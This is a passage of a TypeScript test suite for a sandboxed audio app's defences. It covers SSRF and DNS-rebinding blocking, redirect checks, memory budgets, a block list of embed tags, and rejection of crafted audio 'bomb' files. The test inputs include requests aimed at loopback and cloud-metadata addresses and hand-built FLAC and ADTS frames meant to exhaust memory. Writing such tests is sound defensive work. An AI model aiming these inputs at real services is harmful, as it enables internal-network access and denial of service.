            resume: () => unknown;
          };
          res.statusCode = mock.status;
          res.headers = mock.headers;
          let resDestroyed = false;
          res.destroy = () => {
            resDestroyed = true;
            return res;
          };
          res.resume = () => {
            queueMicrotask(() => {
              if (!resDestroyed) res.emit("end");
            });
            return res;
          };
          cb?.(res as unknown as IncomingMessage);
          if (optsArg.method !== "HEAD" && !resDestroyed) {
            queueMicrotask(() => {
              if (!resDestroyed && mock.body.length) res.emit("data", mock.body);
              if (!resDestroyed) res.emit("end");
            });
          }
        });
        return req;
      };
      return req as unknown as ClientRequest;
    }) as unknown as typeof import("node:https").request;
    return fn;
  };

  // DNS rebinding sequence: first lookup returns public IP (connects directly to 93.184.216.34 with servername preserved);
  // second lookup for the same hostname returns 127.0.0.1 (blocked BEFORE any socket connects).
  const rec = { connects: [] as Array<{ host: string; ip: string; servername?: string; agent?: unknown }> };
  const mockReq = makeMockRequestFn(new Map(), rec);
  let rebindStep = 0;
  const rebindLookup = async () =>
    ++rebindStep === 1
      ? [{ address: "93.184.216.34", family: 4 }]
      : [{ address: "127.0.0.1", family: 4 }];
  const ok1 = await fetchPinnedPublicHttps("https://rebind.example/sample.json", { lookup: rebindLookup, requestFn: mockReq });
  assert.equal(ok1.status, 200);
  assert.equal(ok1.headers["x-content-type-options"], "nosniff");
  assert.equal(ok1.headers["access-control-allow-origin"], "*");
  assert.equal(rec.connects.length, 1);
  assert.deepEqual(rec.connects[0], { host: "rebind.example", ip: "93.184.216.34", servername: "rebind.example", agent: false });
  await assert.rejects(
    () => fetchPinnedPublicHttps("https://rebind.example/sample.json", { lookup: rebindLookup, requestFn: mockReq }),
    /blocked resolved internal IP/,
  );
  assert.equal(rec.connects.length, 1, "rebound private IP must fail inside lookup before any socket connects");

  // Dual-stack, loopback, metadata, LAN, NAT64, empty DNS, and DNS error all fail closed before socket connect.
  const badIpsList: Array<Array<{ address: string; family: number }>> = [
    [{ address: "127.0.0.1", family: 4 }],
    [{ address: "::1", family: 6 }],
    [{ address: "169.254.169.254", family: 4 }],
    [{ address: "93.184.216.34", family: 4 }, { address: "::ffff:127.0.0.1", family: 6 }],
    [{ address: "10.0.0.5", family: 4 }],
    [{ address: "64:ff9b::169.254.169.254", family: 6 }],
    [],
  ];
  for (const ips of badIpsList) {
    const beforeConnects: number = rec.connects.length;
    await assert.rejects(
      () => fetchPinnedPublicHttps("https://evil.example/sample.wav", { lookup: async () => ips, requestFn: mockReq }),
    );
    assert.equal(rec.connects.length, beforeConnects, `should never connect for ${JSON.stringify(ips)}`);
  }

  // Redirect re-validation blocks redirects to HTTP, loopback IP, credentials, or a second-hop rebound hostname.
  const redirMap = new Map<string, MockHop>([
    ["https://start.example/to-loopback", { status: 302, headers: { location: "https://127.0.0.1/secret" }, body: Buffer.alloc(0) }],
    ["https://start.example/to-http", { status: 302, headers: { location: "http://cdn.example/sample.wav" }, body: Buffer.alloc(0) }],
    ["https://start.example/to-cred", { status: 302, headers: { location: "https://u:p@cdn.example/sample.wav" }, body: Buffer.alloc(0) }],
    ["https://start.example/to-rebind", { status: 302, headers: { location: "https://rebind-hop.example/secret" }, body: Buffer.alloc(0) }],
    ["https://start.example/to-good", { status: 302, headers: { location: "https://cdn.example/sample.wav" }, body: Buffer.alloc(0) }],
    ["https://cdn.example/sample.wav", { status: 200, headers: { "content-type": "audio/wav" }, body: Buffer.from("RIFF") }],
    ["https://cdn.example/huge.wav", { status: 200, headers: { "content-type": "audio/wav" }, body: Buffer.alloc(2048) }],
  ]);
  const redirRec = { connects: [] as Array<{ host: string; ip: string; servername?: string; agent?: unknown }> };
  const redirReq = makeMockRequestFn(redirMap, redirRec);
  const redirLookup = async (host: string) =>
    host === "rebind-hop.example"
      ? [{ address: "169.254.169.254", family: 4 }]
      : [{ address: "185.199.108.133", family: 4 }];
  for (const path of ["/to-loopback", "/to-http", "/to-cred", "/to-rebind"]) {
    await assert.rejects(() => fetchPinnedPublicHttps(`https://start.example${path}`, { lookup: redirLookup, requestFn: redirReq }));
  }
  // Cross-origin redirect strips Origin header (preventing local bridge port disclosure), while initial hop retains Origin.
  const capturedHeaders: Array<{ href: string; origin?: unknown }> = [];
  const headerCaptureReq = ((urlArg: string | URL, optsArg: HttpsRequestOptions, cb?: (res: IncomingMessage) => void) => {
    const u = typeof urlArg === "string" ? new URL(urlArg) : urlArg;
    capturedHeaders.push({ href: u.href, origin: (optsArg.headers as Record<string, unknown> | undefined)?.origin });
    return redirReq(urlArg, optsArg, cb);
  }) as unknown as typeof import("node:https").request;
  const okRedir = await fetchPinnedPublicHttps("https://start.example/to-good", {
    headers: { origin: bridgeOrigin },
    lookup: redirLookup,
    requestFn: headerCaptureReq,
  });
  okRedir.release();
  assert.equal(okRedir.status, 200);
  assert.equal(okRedir.body.toString("utf8"), "RIFF");
  assert.deepEqual(capturedHeaders, [
    { href: "https://start.example/to-good", origin: bridgeOrigin },
    { href: "https://cdn.example/sample.wav", origin: undefined },
  ]);
  await assert.rejects(
    () => fetchPinnedPublicHttps("https://cdn.example/huge.wav", { maxBytes: 1024, lookup: redirLookup, requestFn: redirReq }),
    /exceeds maximum size/,
  );

  // Aggregate concurrency, queue, AbortSignal cancellation, and in-flight byte budget bound concurrent large pinned responses.
  const aggBudget = createPinnedHttpsBudget({ maxConcurrent: 2, maxQueued: 1, maxInFlightBytes: 2500 });
  const pendingStreams: Array<{ emit: (chunk: Buffer) => void; end: () => void }> = [];
  const streamingReq = ((urlArg: string | URL, optsArg: HttpsRequestOptions, cb?: (res: IncomingMessage) => void) => {
    const req = new EventEmitter() as EventEmitter & { destroy: (err?: Error) => unknown; end: () => unknown };
    const u = typeof urlArg === "string" ? new URL(urlArg) : urlArg;
    let destroyed = false;
    req.destroy = (err?: Error) => {
      if (destroyed) return req;
      destroyed = true;
      if (err) queueMicrotask(() => req.emit("error", err));
      return req;
    };
    req.end = () => {
      const lookupFn = optsArg.lookup as (
        hostname: string,
        options: { all?: boolean; family?: number },
        callback: (err: NodeJS.ErrnoException | null, addr: string, family?: number) => void,
      ) => void;
      lookupFn(u.hostname, { all: false }, (err) => {
        if (destroyed) return;
        if (err) {
          req.emit("error", err);
          return;
        }
        const res = new EventEmitter() as EventEmitter & { statusCode: number; headers: Record<string, string>; destroy: () => unknown };
        res.statusCode = 200;
        res.headers = { "content-type": "application/octet-stream" };
        res.destroy = () => {
          destroyed = true;
          return res;
        };
        cb?.(res as unknown as IncomingMessage);
        pendingStreams.push({
          emit: (chunk) => {
            if (!destroyed) res.emit("data", chunk);
          },
          end: () => {
            if (!destroyed) res.emit("end");
          },
        });
      });
      return req;
    };
    return req as unknown as ClientRequest;
  }) as unknown as typeof import("node:https").request;

  // Start 2 active requests, 1 queued request (which will abort via signal), and 1 overflow request (rejected immediately).
  const p1 = fetchPinnedPublicHttps("https://cdn.example/a", { budget: aggBudget, lookup: redirLookup, requestFn: streamingReq });
  const p2 = fetchPinnedPublicHttps("https://cdn.example/b", { budget: aggBudget, lookup: redirLookup, requestFn: streamingReq });
  const abortQueued = new AbortController();
  const pQueued = fetchPinnedPublicHttps("https://cdn.example/c", {
    budget: aggBudget,
    signal: abortQueued.signal,
    lookup: redirLookup,
    requestFn: streamingReq,
  });
  await assert.rejects(
    () => fetchPinnedPublicHttps("https://cdn.example/overflow", { budget: aggBudget, lookup: redirLookup, requestFn: streamingReq }),
    /too many concurrent/,
  );
  assert.equal(aggBudget.activeRequests(), 2);
  assert.equal(aggBudget.queuedRequests(), 1);
  abortQueued.abort();
  await assert.rejects(() => pQueued, /aborted/);
  assert.equal(aggBudget.queuedRequests(), 0, "aborted queued request must be removed immediately");

  // Wait for both active streams to open, then stream 1500 bytes into stream 1 (fits 2500) and 1500 bytes into stream 2 (exceeds 2500 -> rejected!).
  await new Promise((r) => setTimeout(r, 10));
  assert.equal(pendingStreams.length, 2);
  pendingStreams[0].emit(Buffer.alloc(1500));
  assert.equal(aggBudget.inFlightBytes(), 1500);
  pendingStreams[1].emit(Buffer.alloc(1500));
  await assert.rejects(() => p2, /aggregate pinned HTTPS memory budget exceeded/);
  assert.equal(aggBudget.inFlightBytes(), 1500, "failed concurrent request must release its byte reservation");
  pendingStreams[0].end();
  const res1 = await p1;
  assert.equal(res1.body.byteLength, 1500);
  assert.equal(aggBudget.inFlightBytes(), 1500, "bytes remain reserved until caller drains or cancels Response");

  // Wrapping in buildBudgetedHttpsResponse keeps BOTH bytes and concurrency slot reserved while unread!
  const response1 = buildBudgetedHttpsResponse(res1, "GET");
  assert.equal(aggBudget.inFlightBytes(), 1500, "unread Response must retain its byte reservation");
  assert.equal(aggBudget.activeRequests(), 1, "unread Response must retain its concurrency slot");

  // A second large request while response1 remains unread cannot bypass the 2500-byte aggregate budget.
  const p3 = fetchPinnedPublicHttps("https://cdn.example/d", { budget: aggBudget, lookup: redirLookup, requestFn: streamingReq });
  await new Promise((r) => setTimeout(r, 10));
  pendingStreams[2].emit(Buffer.alloc(1500));
  await assert.rejects(() => p3, /aggregate pinned HTTPS memory budget exceeded/);
  assert.equal(aggBudget.inFlightBytes(), 1500);
  assert.equal(aggBudget.activeRequests(), 1);

  // Draining response1's body releases its byte reservation and concurrency slot.
  const drained = new Uint8Array(await response1.arrayBuffer());
  assert.equal(drained.byteLength, 1500);
  assert.equal(aggBudget.inFlightBytes(), 0, "draining Response body must release byte reservation");
  assert.equal(aggBudget.activeRequests(), 0, "draining Response body must release concurrency slot");

  // Cancelling an unread Response body also releases its byte reservation and concurrency slot immediately.
  const p4 = fetchPinnedPublicHttps("https://cdn.example/e", { budget: aggBudget, lookup: redirLookup, requestFn: streamingReq });
  await new Promise((r) => setTimeout(r, 10));
  pendingStreams[3].emit(Buffer.alloc(1200));
  pendingStreams[3].end();
  const res4 = await p4;
  const response4 = buildBudgetedHttpsResponse(res4, "GET");
  assert.equal(aggBudget.inFlightBytes(), 1200);
  assert.equal(aggBudget.activeRequests(), 1);
  await response4.body!.cancel();
  assert.equal(aggBudget.inFlightBytes(), 0, "cancelling unread Response must release byte reservation");
  assert.equal(aggBudget.activeRequests(), 0, "cancelling unread Response must release concurrency slot");

  // Aborting via AbortSignal releases an unread Response's reservation immediately too.
  const abortUnread = new AbortController();
  const p5 = fetchPinnedPublicHttps("https://cdn.example/f", {
    budget: aggBudget,
    signal: abortUnread.signal,
    lookup: redirLookup,
    requestFn: streamingReq,
  });
  await new Promise((r) => setTimeout(r, 10));
  pendingStreams[4].emit(Buffer.alloc(1000));
  pendingStreams[4].end();
  const res5 = await p5;
  const response5 = buildBudgetedHttpsResponse(res5, "GET", abortUnread.signal);
  assert.equal(aggBudget.inFlightBytes(), 1000);
  assert.equal(aggBudget.activeRequests(), 1);
  abortUnread.abort();
  assert.equal(aggBudget.inFlightBytes(), 0, "aborting unread Response must release byte reservation");
  assert.equal(aggBudget.activeRequests(), 0, "aborting unread Response must release concurrency slot");
  await assert.rejects(() => response5.arrayBuffer());

  // 4. computeInlineAttachmentBytes computes true decoded sizes instead of trusting client-supplied `size`.
  assert.equal(computeInlineAttachmentBytes("text", "héllo"), Buffer.byteLength("héllo", "utf8"));
  assert.equal(computeInlineAttachmentBytes("image", Buffer.from("0123456789").toString("base64")), 10);
  assert.equal(computeInlineAttachmentBytes("audio", Buffer.from("abc").toString("base64")), 3);

  // 5. Cumulative live audio budget: enforces retained limit, rolls back failed native calls, releases finalized objects, and transfers context->buffer lifetime.
  const entries = new Map<object, { held: number; token?: object }>();
  let triggerCleanup: ((held: number) => void) | undefined;
  const budget = createAudioSampleBudget({
    maxSamples: 1000,
    createRegistry: (cleanup) => {
      triggerCleanup = cleanup;
      return {
        register(target: object, heldValue: number, token?: object) {
          entries.set(target, { held: heldValue, token });
        },
        unregister(token: object) {
          for (const [k, v] of entries) {
            if (v.token === token) {
              entries.delete(k);
              return true;
            }
          }
          return false;
        },
      };
    },
  });
  // Failed native allocation rolls back immediately.
  const rbFail = budget.reserve(600, "createBuffer");
  assert.equal(budget.liveSamples(), 600);
  rbFail();
  assert.equal(budget.liveSamples(), 0);
  // Two retained allocations of 600 + 400 fill the budget; a third 1-sample allocation throws RangeError.
  const objA = {};
  const tokenA = {};
  const rbA = budget.reserve(600, "OfflineAudioContext");
  budget.commit(objA, 600, rbA, tokenA);
  const objB = {};
  const rbB = budget.reserve(400, "AudioBuffer");
  budget.commit(objB, 400, rbB);
  assert.throws(() => budget.reserve(1, "AudioBuffer"), /maximum audio sample budget/);
  // Transferring OfflineAudioContext's reservation to its rendered AudioBuffer keeps 1000 live without double-counting.
  const renderedBuf = {};
  budget.transfer(tokenA, renderedBuf, 600);
  assert.equal(entries.has(objA), false);
  assert.equal(entries.has(renderedBuf), true);
  assert.equal(budget.liveSamples(), 1000);
  // Once earlier objects are finalized by GC, their samples are released so lifetime allocations > maxSamples succeed.
  const heldA = entries.get(renderedBuf)!.held;
  entries.delete(renderedBuf);
  triggerCleanup!(heldA);
  assert.equal(budget.liveSamples(), 400);
  const objC = {};
  const rbC = budget.reserve(600, "createBuffer");
  budget.commit(objC, 600, rbC);
  assert.equal(budget.liveSamples(), 1000);

  // 6. estimateEncodedAudioSamples bounds WAV, resampling amplification, FLAC (STREAMINFO + zero-totalSamples CRC-8 frames),
  // Ogg Vorbis/Opus (with zero-padding tolerance), MP3 (with zero-padding tolerance), MP4, and fails closed on WebM/unknown.
  const makeWavHeader = (ch: number, sr: number, bits: number, dataBytes: number, payloadLen = 0): Uint8Array => {
    const out = new Uint8Array(44 + payloadLen);
    const dv = new DataView(out.buffer);
    out.set([0x52, 0x49, 0x46, 0x46], 0);
    dv.setUint32(4, 36 + dataBytes, true);
    out.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
    dv.setUint32(16, 16, true);
    dv.setUint16(20, 1, true);
    dv.setUint16(22, ch, true);
    dv.setUint32(24, sr, true);
    dv.setUint32(28, sr * ch * (bits / 8), true);
    dv.setUint16(32, ch * (bits / 8), true);
    dv.setUint16(34, bits, true);
    out.set([0x64, 0x61, 0x74, 0x61], 36);
    dv.setUint32(40, dataBytes, true);
    return out;
  };
  assert.equal(estimateEncodedAudioSamples(makeWavHeader(1, 44100, 16, 256, 256), MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, true);
  assert.equal(estimateEncodedAudioSamples(makeWavHeader(2, 44100, 16, 128_000_000), MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);
  // Resampling amplification: 8 kHz mono 2M samples fits 32M raw, but resampled to 192 kHz = 48M samples (> 32M) -> rejected!
  assert.equal(estimateEncodedAudioSamples(makeWavHeader(1, 8000, 16, 4_000_000), MAX_UNTRUSTED_AUDIO_SAMPLES, 192000).ok, false);

  // FLAC with STREAMINFO claiming 40M samples is rejected.
  const flacBig = new Uint8Array(42);
  flacBig.set([0x66, 0x4c, 0x61, 0x43, 0x80, 0x00, 0x00, 0x22], 0);
  flacBig[18] = 0x0a;
  flacBig[19] = 0xc4;
  flacBig[20] = 0x42; // 44100 Hz, 2ch
  flacBig[21] = 0xf0;
  new DataView(flacBig.buffer).setUint32(22, 20_000_001, false);
  assert.equal(estimateEncodedAudioSamples(flacBig, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  // FLAC with STREAMINFO totalSamples=0 + crafted CRC-8-valid 65536-sample frames exceeding budget is rejected.
  const flacCrc8 = (buf: Uint8Array, s: number, e: number) => {
    let crc = 0;
    for (let i = s; i < e; i++) {
      crc ^= buf[i];
      for (let bit = 0; bit < 8; bit++) crc = crc & 0x80 ? ((crc << 1) ^ 0x07) & 0xff : (crc << 1) & 0xff;
    }
    return crc;
  };
  const flacZeroTotal = new Uint8Array(42 + 600 * 10);
  flacZeroTotal.set([0x66, 0x4c, 0x61, 0x43, 0x80, 0x00, 0x00, 0x22], 0);
  flacZeroTotal[18] = 0x0a;
  flacZeroTotal[19] = 0xc4;
  flacZeroTotal[20] = 0x42; // 44100 Hz, 2ch
  flacZeroTotal[21] = 0xf0; // totalSamples = 0!
  for (let f = 0; f < 600; f++) {
    const o = 42 + f * 10;
    // sync FF F8, bsCode=7 (16-bit blocksize), srCode=9 (44.1kHz), chCode=1 (2ch), ssCode=4 (16-bit), frame#=0, bs-1=65535
    flacZeroTotal.set([0xff, 0xf8, 0x79, 0x18, 0x00, 0xff, 0xff], o);
    flacZeroTotal[o + 7] = flacCrc8(flacZeroTotal, o, o + 7);
  }
  assert.equal(estimateEncodedAudioSamples(flacZeroTotal, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  // Valid small MP3 with @strudel/soundfonts-style trailing zero padding passes; excessive MP3 frame flood is rejected.
  // MPEG1 Layer 3, 128 kbps (brIdx=9), 44100 Hz (srIdx=0), pad=0, stereo (chMode=0) -> frameSize = 417, 1152*2 = 2304 samples/frame.
  const smallMp3 = new Uint8Array(417 * 2 + 200); // trailing 200 zero bytes
  smallMp3.set([0xff, 0xfb, 0x90, 0x00], 0);
  smallMp3.set([0xff, 0xfb, 0x90, 0x00], 417);
  const mp3Res = estimateEncodedAudioSamples(smallMp3, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100);
  assert.equal(mp3Res.ok, true);
  if (mp3Res.ok) assert.equal(mp3Res.samples, 4608);
  assert.equal(estimateEncodedAudioSamples(smallMp3, 4000, 44100).ok, false);

  // MAX_DECODE_INPUT_BYTES stays aligned with cli/samples.ts MAX_ASSET_BYTES (50 MiB).
  assert.equal(MAX_DECODE_INPUT_BYTES, 50 * 1024 * 1024);

  // MP4 pre-decode estimator: accepts positive-duration audio tracks, rejects zero-duration & fragmented (moof/mvex) MP4s.
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    new DataView(out.buffer).setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const makeMp4 = (mdhdDuration: number, withMoof = false): Uint8Array => {
    const ftyp = box("ftyp", new Uint8Array([0x4d, 0x34, 0x41, 0x20, 0, 0, 0, 0]));
    const mvhdBody = new Uint8Array(20);
    new DataView(mvhdBody.buffer).setUint32(12, 44100, false);
    new DataView(mvhdBody.buffer).setUint32(16, mdhdDuration, false);
    const mdhdBody = new Uint8Array(20);
    new DataView(mdhdBody.buffer).setUint32(12, 44100, false);
    new DataView(mdhdBody.buffer).setUint32(16, mdhdDuration, false);
    const hdlrBody = new Uint8Array(12);
    hdlrBody.set([0x73, 0x6f, 0x75, 0x6e], 8); // "soun"
    const moov = box("moov", concatU8(box("mvhd", mvhdBody), box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody))))));
    return withMoof ? concatU8(ftyp, moov, box("moof", new Uint8Array(8))) : concatU8(ftyp, moov);
  };
  const okMp4 = estimateEncodedAudioSamples(makeMp4(44100, false), MAX_UNTRUSTED_AUDIO_SAMPLES, 44100);
  assert.equal(okMp4.ok, true);
  if (okMp4.ok) assert.equal(okMp4.samples, 88200);
  assert.equal(estimateEncodedAudioSamples(makeMp4(0, false), MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false, "zero-duration MP4 audio track must be rejected");
  assert.equal(estimateEncodedAudioSamples(makeMp4(44100, true), MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false, "fragmented MP4 with moof box must be rejected");

  // Unrecognized / WebM container fails closed before native decodeAudioData.
  assert.equal(estimateEncodedAudioSamples(new Uint8Array([0x1a, 0x45, 0xdf, 0xa3, 0x00, 0x00, 0x00, 0x00])).ok, false);

  // 7. createLiveCycleOnsetTracker deduplicates overlapping Cyclist look-ahead queries while preserving chords and enforcing 4096 cap.
  const tracker = createLiveCycleOnsetTracker(4096);
  const hapAt = (t: number) => ({ hasOnset: () => true, whole: { begin: { valueOf: () => t } } });
  // Querying overlapping windows containing the same 3-note chord at t=0.25 500 times counts it once (3 total, not 1500!).
  for (let i = 0; i < 500; i++) {
    assert.equal(tracker.recordTick(0.2, [hapAt(0.25), hapAt(0.25), hapAt(0.25)], 256), true);
  }
  assert.equal(tracker.cycleTotal(0), 3, "overlapping look-ahead ticks must not double-count identical onsets while preserving simultaneous chord haps");
  // Window crossing cycle 0 -> 1 boundary deduplicates t=1.05 when cycle 1 tick re-queries it.
  assert.equal(tracker.recordTick(0.9, [hapAt(0.95), hapAt(1.05)], 256), true);
  assert.equal(tracker.recordTick(1.0, [hapAt(1.05), hapAt(1.15)], 256), true);
  assert.equal(tracker.cycleTotal(0), 4);
  assert.equal(tracker.cycleTotal(1), 2);
  // Advancing across 10 cycles prunes old cycle buckets so state stays O(1).
  for (let c = 2; c <= 12; c++) {
    assert.equal(tracker.recordTick(c, [hapAt(c + 0.1)], 256), true);
  }
  assert.ok(tracker.trackedCycles() <= 4, `old cycles must be pruned (got ${tracker.trackedCycles()})`);
  // 4097 distinct onsets within a single cycle (spread across non-overlapping ticks) trips the 4096 cap.
  const floodTracker = createLiveCycleOnsetTracker(4096);
  let tripped = false;
  for (let chunk = 0; chunk < 20; chunk++) {
    const batch = Array.from({ length: 250 }, (_, j) => hapAt(20 + (chunk * 250 + j) / 5000));
    if (!floodTracker.recordTick(20 + chunk * 0.05, batch, 300)) {
      tripped = true;
      break;
    }
  }
  assert.equal(tripped, true, "4097 distinct onsets in one cycle must still trip the 4096-event cap");
});

test("Pass 14: shared sandbox tag checks, cumulative graphics/WebGL budgets, ADTS AAC pre-decode estimation, and main-renderer analyzeAudio bounds", async () => {
  // 1. isBlockedSandboxTag handles case-insensitivity and XML namespace prefixes while allowing safe tags.
  for (const blocked of ["iframe", "IFRAME", "xhtml:iframe", "frame", "OBJECT", "svg:embed", "portal", "fencedframe"]) {
    assert.equal(isBlockedSandboxTag(blocked), true, `expected ${blocked} to be blocked`);
  }
  for (const allowed of ["canvas", "div", "span", "svg:path", "video"]) {
    assert.equal(isBlockedSandboxTag(allowed), false, `expected ${allowed} to be allowed`);
  }

  // 2. createByteBudget tracks immutable & mutable allocations, rollback, explicit release, and GC cleanup.
  const entries = new Map<object, { held: number; token?: object }>();
  let triggerCleanup: ((held: number) => void) | undefined;
  const budget = createByteBudget({
    maxBytes: 1000,
    createRegistry: (cleanup) => {
      triggerCleanup = cleanup;
      return {
        register(target: object, heldValue: number, token?: object) {
          entries.set(target, { held: heldValue, token });
        },
        unregister(token: object) {
          for (const [k, v] of entries) {
            if (v.token === token) {
              entries.delete(k);
              return true;
            }
          }
          return false;
        },
      };
    },
  });
  const texA = {};
  const upd1 = budget.prepareObjectUpdate(texA, 600, "texA");
  assert.equal(budget.liveBytes(), 600);
  upd1.rollback();
  assert.equal(budget.liveBytes(), 0, "rolled-back object update must not retain bytes");

  const upd2 = budget.prepareObjectUpdate(texA, 600, "texA");
  upd2.commit();
  assert.equal(budget.liveBytes(), 600);
  assert.equal(budget.objectBytes(texA), 600);

  // Growing in place only charges the delta (+300 -> 900); shrinking releases immediately (900 -> 200).
  const updGrow = budget.prepareObjectUpdate(texA, 900, "texA");
  assert.equal(budget.liveBytes(), 900);
  updGrow.commit();
  assert.throws(() => budget.prepareObjectUpdate({}, 200, "texOverflow"), /exceeds maximum budget/);
  const updShrink = budget.prepareObjectUpdate(texA, 200, "texA");
  updShrink.commit();
  assert.equal(budget.liveBytes(), 200);

  // Explicit delete releases once without double-subtracting.
  budget.releaseObject(texA);
  budget.releaseObject(texA);
  assert.equal(budget.liveBytes(), 0);
  assert.equal(entries.size, 0);

  // Immutable reserve + commit + GC release.
  const imgA = {};
  const rbA = budget.reserve(700, "ImageData");
  budget.commit(imgA, 700, rbA);
  assert.equal(budget.liveBytes(), 700);
  assert.throws(() => budget.reserve(400, "ImageData"), /exceeds maximum budget/);
  const held = entries.get(imgA)!.held;
  entries.delete(imgA);
  triggerCleanup!(held);
  assert.equal(budget.liveBytes(), 0);

  // 3. webglBytesPerPixel & estimateWebglMipChainBytes conservatively bound formats & mipmaps.
  assert.equal(webglBytesPerPixel(0x8058 /* RGBA8 */), 4);
  assert.equal(webglBytesPerPixel(0x8814 /* RGBA32F */), 16);
  assert.equal(webglBytesPerPixel(0x822f /* RG16F */), 4);
  assert.equal(webglBytesPerPixel(0x1908 /* RGBA */, 0x1908, 0x1406 /* FLOAT */), 16);
  assert.equal(webglBytesPerPixel(0xdeadbeef), 16, "unknown WebGL format must fail safe to 16 bpp");
  assert.equal(estimateWebglMipChainBytes(4, 4, 1, 3, 4), (16 + 4 + 1) * 4);

  // 4. ADTS AAC pre-decode estimation handles 7-byte, 9-byte CRC, ID3v2-prefixed, and HE-AAC frames, and rejects bombs.
  const makeAdtsFrame = (opts: { srIdx: number; chCfg: number; frameLen: number; blocks?: number; crc?: boolean }): Uint8Array => {
    const out = new Uint8Array(opts.frameLen);
    out[0] = 0xff;
    out[1] = opts.crc ? 0xf0 : 0xf1;
    out[2] = (1 << 6) | ((opts.srIdx & 0x0f) << 2) | ((opts.chCfg >> 2) & 0x01);
    out[3] = ((opts.chCfg & 0x03) << 6) | ((opts.frameLen >> 11) & 0x03);
    out[4] = (opts.frameLen >> 3) & 0xff;
    out[5] = ((opts.frameLen & 0x07) << 5) | 0x1f;
    out[6] = 0xfc | (((opts.blocks ?? 1) - 1) & 0x03);
    return out;
  };
  // 2 stereo 44.1 kHz ADTS frames (srIdx=4, chCfg=2, 7B payload each => 1 block of 1024 samples) => 2 * 1024 * 2 = 4096 samples.
  const adtsFrameA = makeAdtsFrame({ srIdx: 4, chCfg: 2, frameLen: 14 });
  const adtsFrameB = makeAdtsFrame({ srIdx: 4, chCfg: 2, frameLen: 16, crc: true });
  const smallAdts = new Uint8Array(30);
  smallAdts.set(adtsFrameA, 0);
  smallAdts.set(adtsFrameB, 14);
  const adtsOk = estimateEncodedAudioSamples(smallAdts, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100);
  assert.equal(adtsOk.ok, true);
  if (adtsOk.ok) assert.equal(adtsOk.samples, 4096);

  // ID3v2-prefixed low-sample-rate (22050 Hz, srIdx=7) ADTS frame uses conservative 2048-sample HE-AAC block bound.
  const id3Hdr = new Uint8Array([0x49, 0x44, 0x33, 3, 0, 0, 0, 0, 0, 4, 0, 0, 0, 0]);
  const heFrame = makeAdtsFrame({ srIdx: 7, chCfg: 2, frameLen: 12 });
  const id3Adts = new Uint8Array(id3Hdr.length + heFrame.length);
  id3Adts.set(id3Hdr, 0);
  id3Adts.set(heFrame, id3Hdr.length);
  const heRes = estimateEncodedAudioSamples(id3Adts, MAX_UNTRUSTED_AUDIO_SAMPLES, 22050);
  assert.equal(heRes.ok, true);
  if (heRes.ok) assert.equal(heRes.samples, 4096);

  // Tiny 35 KiB ADTS bomb (4000 frames * 4 blocks * 2048 samples * 2ch = 65.5M samples) is rejected before decode.
  const bombFrame = makeAdtsFrame({ srIdx: 7, chCfg: 2, frameLen: 9, blocks: 4 });
  const adtsBomb = new Uint8Array(bombFrame.length * 4000);
  for (let i = 0; i < 4000; i++) adtsBomb.set(bombFrame, i * bombFrame.length);
  assert.equal(estimateEncodedAudioSamples(adtsBomb, MAX_ANALYSIS_AUDIO_SAMPLES, 22050).ok, false);

  // ADTS channel_configuration 0 (PCE-defined channel count) must fail closed even when followed by MP3 bytes.
  const pceSingle = makeAdtsFrame({ srIdx: 4, chCfg: 0, frameLen: 16 });
  assert.equal(estimateEncodedAudioSamples(pceSingle, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);
  const pceChainedWithMp3 = new Uint8Array(32 + 417);
  pceChainedWithMp3.set(pceSingle, 0);
  pceChainedWithMp3.set(pceSingle, 16);
  pceChainedWithMp3.set([0xff, 0xfb, 0x90, 0x00], 32);
  assert.equal(estimateEncodedAudioSamples(pceChainedWithMp3, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  // ID3v2-prefixed MP3 with an accidental ADTS-looking header before real MP3 frames must fall back to MP3 estimation.
  const falseAdts = makeAdtsFrame({ srIdx: 4, chCfg: 2, frameLen: 12 });
  const mp3WithFalseAdts = new Uint8Array(id3Hdr.length + falseAdts.length + 417 * 2);
  mp3WithFalseAdts.set(id3Hdr, 0);
  mp3WithFalseAdts.set(falseAdts, id3Hdr.length);
  mp3WithFalseAdts.set([0xff, 0xfb, 0x90, 0x00], id3Hdr.length + falseAdts.length);
  mp3WithFalseAdts.set([0xff, 0xfb, 0x90, 0x00], id3Hdr.length + falseAdts.length + 417);
  const fallbackMp3 = estimateEncodedAudioSamples(mp3WithFalseAdts, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100);
  assert.equal(fallbackMp3.ok, true);
  if (fallbackMp3.ok) assert.equal(fallbackMp3.samples, 4608);

  // Long ID3v2-prefixed MP3 (>64 KiB) with a leading false ADTS header also falls back instead of failing ADTS framing.
  const longMp3WithFalseAdts = new Uint8Array(id3Hdr.length + falseAdts.length + 417 * 170);
  longMp3WithFalseAdts.set(id3Hdr, 0);
  longMp3WithFalseAdts.set(falseAdts, id3Hdr.length);
  for (let i = 0; i < 170; i++) {
    longMp3WithFalseAdts.set([0xff, 0xfb, 0x90, 0x00], id3Hdr.length + falseAdts.length + i * 417);
  }
  const longFallback = estimateEncodedAudioSamples(longMp3WithFalseAdts, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100);
  assert.equal(longFallback.ok, true);
  if (longFallback.ok) assert.equal(longFallback.samples, 170 * 2304);

  // Confirmed ADTS stream (2+ chained frames) that loses framing into MP3 bytes must fail closed (no MP3 fallback).
